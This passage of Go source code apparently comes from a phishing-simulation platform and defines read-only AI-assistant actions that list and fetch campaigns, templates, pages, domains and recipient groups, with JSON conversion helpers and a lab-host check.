// It is kept as a thin wrapper around aiIsLabHost so both checks stay
// consistent across all actions.
func aiValidHostname(host string) bool {
	return aiIsLabHost(host)
}

// aiDecode fills a model from a JSON body. The body has the same shape the
// REST API accepts, so the model's own JSON handling applies.
func aiDecode(body map[string]interface{}, target interface{}) error {
	raw, err := json.Marshal(body)
	if err != nil {
		return err
	}
	return json.Unmarshal(raw, target)
}

// aiToMap turns a service result into the generic map a response carries
func aiToMap(v interface{}) (map[string]interface{}, error) {
	raw, err := json.Marshal(v)
	if err != nil {
		return nil, err
	}
	out := map[string]interface{}{}
	if err := json.Unmarshal(raw, &out); err != nil {
		return nil, err
	}
	return out, nil
}

// listRecipientGroups lists all recipient groups
func (a *AIAssistant) listRecipientGroups(ctx context.Context, session *model.Session) AIActionResponse {
	if a.RecipientGroupSvc == nil {
		return aiFailMsg("recipient group service not available")
	}
	result, err := a.RecipientGroupSvc.GetAll(ctx, session, nil, &repository.RecipientGroupOption{
		QueryArgs: &vo.QueryArgs{Limit: aiListLimit},
	})
	if err != nil {
		return aiFail(err)
	}
	rows := []map[string]interface{}{}
	for _, g := range result.Rows {
		if g == nil {
			continue
		}
		row := map[string]interface{}{}
		if id, err := g.ID.Get(); err == nil {
			row["id"] = id.String()
		}
		if name, err := g.Name.Get(); err == nil {
			row["name"] = name.String()
		}
		rows = append(rows, row)
	}
	return aiOK(map[string]interface{}{
		"groups": rows,
		"count":  len(rows),
	})
}

// listTemplates lists all campaign templates
func (a *AIAssistant) listTemplates(ctx context.Context, session *model.Session) AIActionResponse {
	result, err := a.CampaignTemplateSvc.GetAll(ctx, session, nil, nil, &repository.CampaignTemplateOption{
		QueryArgs: &vo.QueryArgs{Limit: aiListLimit},
	})
	if err != nil {
		return aiFail(err)
	}
	rows := []map[string]interface{}{}
	for _, t := range result.Rows {
		if t == nil {
			continue
		}
		row := map[string]interface{}{}
		if id, err := t.ID.Get(); err == nil {
			row["id"] = id.String()
		}
		if name, err := t.Name.Get(); err == nil {
			row["name"] = name.String()
		}
		rows = append(rows, row)
	}
	return aiOK(map[string]interface{}{
		"templates": rows,
		"count":     len(rows),
	})
}

// getCampaign gets a campaign by ID
func (a *AIAssistant) getCampaign(ctx context.Context, session *model.Session, params map[string]interface{}) AIActionResponse {
	campaignID, err := aiUUID(params, "campaign_id")
	if err != nil {
		return aiFail(err)
	}
	campaign, err := a.CampaignSvc.GetByID(ctx, session, campaignID, nil)
	if err != nil {
		return aiFail(err)
	}
	data, err := aiToMap(campaign)
	if err != nil {
		return aiFail(err)
	}
	return aiOK(data)
}

// getPage gets a page by ID
func (a *AIAssistant) getPage(ctx context.Context, session *model.Session, params map[string]interface{}) AIActionResponse {
	pageID, err := aiUUID(params, "page_id")
	if err != nil {
		return aiFail(err)
	}
	page, err := a.PageSvc.GetByID(ctx, session, pageID, &repository.PageOption{})
	if err != nil {
		return aiFail(err)
	}
	data, err := aiToMap(page)
	if err != nil {
		return aiFail(err)
	}
	return aiOK(data)
}

// getDomain gets a domain by ID
func (a *AIAssistant) getDomain(ctx context.Context, session *model.Session, params map[string]interface{}) AIActionResponse {
	domainID, err := aiUUID(params, "domain_id")
	if err != nil {
		return aiFail(err)
	}
	domain, err := a.DomainSvc.GetByID(ctx, session, domainID, &repository.DomainOption{})
	if err != nil {
		return aiFail(err)
	}
	data, err := aiToMap(domain)
	if err != nil {
		return aiFail(err)
	}
	return aiOK(data)
}

// getRecipientGroup gets a recipient group by ID
func (a *AIAssistant) getRecipientGroup(ctx context.Context, session *model.Session, params map[string]interface{}) AIActionResponse {
	groupID, err := aiUUID(params, "group_id")
	if err != nil {
		return aiFail(err)
	}
	group, err := a.RecipientGroupSvc.GetByID(ctx, session, groupID, &repository.RecipientGroupOption{})
	if err != nil {
		return aiFail(err)
	}
	data, err := aiToMap(group)
	if err != nil {
		return aiFail(err)
	}
	return aiOK(data)
}

// getTemplate gets a template by ID
func (a *AIAssistant) getTemplate(ctx context.Context, session *model.Session, params map[string]interface{}) AIActionResponse {
	templateID, err := aiUUID(params, "template_id")
	if err != nil {
		return aiFail(err)
	}
	template, err := a.CampaignTemplateSvc.GetByID(ctx, session, templateID, &repository.CampaignTemplateOption{})
	if err != nil {
		return aiFail(err)
	}
	data, err := aiToMap(template)
	if err != nil {
		return aiFail(err)
	}
	return aiOK(data)
}